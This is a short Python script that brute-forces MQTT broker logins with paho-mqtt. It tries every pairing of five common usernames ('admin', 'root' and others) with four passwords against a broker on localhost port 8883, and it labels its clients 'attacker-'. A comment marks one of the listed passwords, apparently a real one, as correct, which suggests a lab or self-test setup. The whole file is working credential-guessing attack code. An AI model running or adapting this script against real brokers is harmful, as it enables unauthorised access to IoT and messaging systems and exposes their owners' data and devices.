import paho.mqtt.client as mqtt
import time

BROKER = "localhost"
PORT = 8883

def on_connect(client, userdata, flags, rc):
    if rc == 0:
        print(f"Success with user: {client._username}")
    else:
        print(f"Failed with user: {client._username}")

users = ["admin", "user", "guest", "test", "root"]
passwords = ["password", "1234", "Is@060106", "admin"] # Include the correct password

for user in users:
    for password in passwords:
        client = mqtt.Client(client_id=f"attacker-{user}")
        client.username_pw_set(user, password)
        client.on_connect = on_connect
        try:
            client.connect(BROKER, PORT, 60)
            client.loop_start()
            time.sleep(0.5) # Wait half a second
            client.loop_stop()
            client.disconnect()
        except Exception as e:
            print(f"Connection error: {e}")